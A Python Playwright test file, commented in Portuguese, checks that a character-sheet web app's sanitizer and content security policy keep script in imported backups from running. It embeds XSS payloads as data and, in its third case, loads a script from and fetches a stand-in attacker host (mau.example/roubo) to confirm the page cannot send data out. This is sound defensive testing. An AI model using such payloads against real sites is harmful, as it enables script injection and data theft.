"""Proteção contra código malicioso (tools/csp.mjs): código que chega num backup não roda, nem entrando na página à força.
Que ela não barra nada do site, a bateria inteira confere (o vigia de apoio.py)."""
import asyncio
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from apoio import *  # noqa: E402,F401,F403

falhas = []
MAU = '<img src=x onerror="window.__xss=1">'


def checar(ok, msg):
    print(('ok   ' if ok else 'FALHOU: ') + msg)
    if not ok:
        falhas.append(msg)


async def carregar(b, erros, quadro):
    ctx = await b.new_context(viewport={'width': 1400, 'height': 900}); await ctx.route('**/*', handler)
    pg = await ctx.new_page(); pg.on('pageerror', lambda e: erros.append(str(e)))
    await pg.goto('https://ficha.test/index.html#solo=1'); await pg.wait_for_timeout(1200)
    d = {'app': 'cpr-ficha', 'versao': 1, 'sistema': 'cpr', 'ficha': {'NOME': MAU}, 'quadro': quadro,
         'notas': {'cur': 0, 'pages': [{'title': MAU, 'html': f'<b>ok</b>{MAU}<svg><script>window.__xss=1</script></svg>', 'imgs': []}]}}
    await pg.evaluate("(t)=>{__backup.aplicarBackupTexto(t);setTimeout(()=>{const o=document.querySelector('.cfm .ok');if(o)o.click()},300)}", json.dumps(d))
    await pg.wait_for_timeout(3000)
    checar('onerror' in await pg.evaluate("localStorage.getItem('cpr-ficha-v1')||''"), 'o backup carregou')
    return pg


async def main():
    async with async_playwright() as p:
        b = await lancar(p); erros = []
        # 1) backup com código no número do ping, no nome, no título e no texto das anotações
        pg = await carregar(b, erros, {'v': 2, 'fundo': 'grade', 'tiles': {}, 'links': [], 'items': [{'t': 'ping', 'id': 'a', 'n': MAU, 'x': 50, 'y': 50}]})
        await pg.evaluate('showPage(3)'); await pg.wait_for_timeout(500)
        html = await pg.evaluate("document.querySelector('#npedit').innerHTML")
        checar('ok' in html and '<img' not in html and 'script' not in html, f'anotações limpas: {html}')
        await pg.evaluate('showPage(4)'); await pg.wait_for_timeout(700)
        ping = await pg.evaluate("(document.querySelector('.bping b')||{}).innerHTML")
        checar(ping and ping.startswith('PING ') and '<' not in ping, f'o ping é só texto: {ping}')
        checar(await pg.evaluate('window.__xss') is None, 'nada do backup rodou')
        # 2) quadro de páginas (backup antigo) indo direto pra impressão
        pg = await carregar(b, erros, {'cur': 0, 'pages': [{'title': MAU, 'items': []}]})
        await pg.evaluate("dispatchEvent(new Event('beforeprint'))"); await pg.wait_for_timeout(500)
        n = await pg.evaluate("[document.querySelectorAll('#print-root .phead').length,document.querySelectorAll('#print-root .phead img').length]")
        checar(n[0] >= 2 and n[1] == 0, f'os títulos na impressão são só texto: {n}')
        checar(await pg.evaluate('window.__xss') is None, 'nada rodou na impressão')
        # 3) código que passasse pela limpeza: a lista não deixa rodar, nem mandar dados pra fora
        ctx = await b.new_context(vigiar=False); await ctx.route('**/*', handler)
        await ctx.route('https://mau.example/**', lambda r: r.fulfill(body='window.__xss=2', content_type='text/javascript', headers={'access-control-allow-origin': '*'}))
        pg = await ctx.new_page(); pg.on('pageerror', lambda e: erros.append(str(e)))
        await pg.goto('https://ficha.test/index.html#solo=1'); await pg.wait_for_timeout(1200)
        saiu = await pg.evaluate("""async(m)=>{const d=document.createElement('div');d.innerHTML=m;document.body.append(d);
          const s=document.createElement('script');s.textContent='window.__xss=3';document.head.append(s);
          const f=document.createElement('script');f.src='https://mau.example/a.js';document.head.append(f);
          return fetch('https://mau.example/roubo').then(()=>true,()=>false)}""", MAU)
        await pg.wait_for_timeout(1000)
        checar(await pg.evaluate('window.__xss') is None, 'código colado na página não roda')
        checar(not saiu, 'a página não conversa com endereço fora da lista')
        print('errors', erros)
        await b.close()
    if falhas:
        sys.exit(1)

asyncio.run(main())
